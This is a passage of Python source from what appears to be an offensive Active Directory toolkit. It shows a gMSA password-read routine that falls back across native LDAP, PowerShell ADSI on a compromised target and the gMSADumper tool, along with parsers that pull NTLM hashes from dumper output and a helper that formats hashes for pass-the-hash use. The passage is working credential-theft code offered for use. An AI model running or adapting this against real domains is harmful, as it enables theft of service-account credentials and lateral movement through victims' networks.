        2. PowerShell ADSI (on target via session).
        3. gMSADumper external tool.
        """
        # --- Strategy 1: Native LDAP (attacker-side) ---
        logger.debug("Trying native LDAP password read for %s ...", target_sam)
        result = self._native_ldap_read_password(
            rhost, ldap_port, domain, username, password,
            ntlm_hash, target_sam, use_ssl=use_ssl,
        )
        if result:
            logger.info(
                "gMSA password read succeeded via native LDAP for %s",
                target_sam,
            )
            return result

        # --- Strategy 2: PowerShell ADSI (target-side) ---
        logger.debug("Trying PowerShell ADSI password read for %s ...", target_sam)
        result = await self._powershell_adsi_read_password(
            session, domain, target_sam,
        )
        if result:
            logger.info(
                "gMSA password read succeeded via PowerShell ADSI for %s",
                target_sam,
            )
            return result

        # --- Strategy 3: gMSADumper external tool ---
        logger.debug("Trying gMSADumper password read for %s ...", target_sam)
        result = await self._gmsadumper_read_password(
            session, rhost, domain, username, password,
            ntlm_hash, target_sam,
        )
        if result:
            logger.info(
                "gMSA password read succeeded via gMSADumper for %s",
                target_sam,
            )
            return result

        return None

    # ======================================================================
    # gMSADumper output parsers
    # ======================================================================

    def _parse_gmsa_dumper_output(
        self, output: str,
    ) -> list[dict[str, Any]]:
        """Parse gMSADumper output into account list."""
        accounts: list[dict[str, Any]] = []
        for line in output.splitlines():
            line = line.strip()
            if not line or line.startswith("Users") or line.startswith("-"):
                continue
            # Format: account:::ntlm_hash
            if ":::" in line:
                parts = line.split(":::")
                accounts.append({
                    "samAccountName": parts[0].strip(),
                    "description": "",
                })
        return accounts

    def _parse_gmsa_hash(
        self, output: str, target_sam: str,
    ) -> dict[str, str] | None:
        """Extract NTLM hash for a specific account from gMSADumper output."""
        target_lower = target_sam.lower().rstrip("$")
        for line in output.splitlines():
            line = line.strip()
            if ":::" in line:
                parts = line.split(":::")
                acct = parts[0].strip().lower().rstrip("$")
                if acct == target_lower and len(parts) >= 2:
                    nt_hash = parts[-1].strip()
                    return {"nt_hash": nt_hash, "previous_nt_hash": ""}
        return None

    # ======================================================================
    # Internal helpers -- utility
    # ======================================================================

    @staticmethod
    def _normalize_ntlm_hash(ntlm_hash: str) -> str:
        """Ensure the NTLM hash is in ``LM:NT`` format."""
        if ":" in ntlm_hash:
            return ntlm_hash
        if len(ntlm_hash) == 32:
            return f"aad3b435b51404eeaad3b435b51404ee:{ntlm_hash}"
        return ntlm_hash

    @staticmethod
    def _domain_to_base_dn(domain: str) -> str:
        """Convert ``corp.local`` to ``DC=corp,DC=local``."""
        return ",".join(f"DC={part}" for part in domain.split("."))
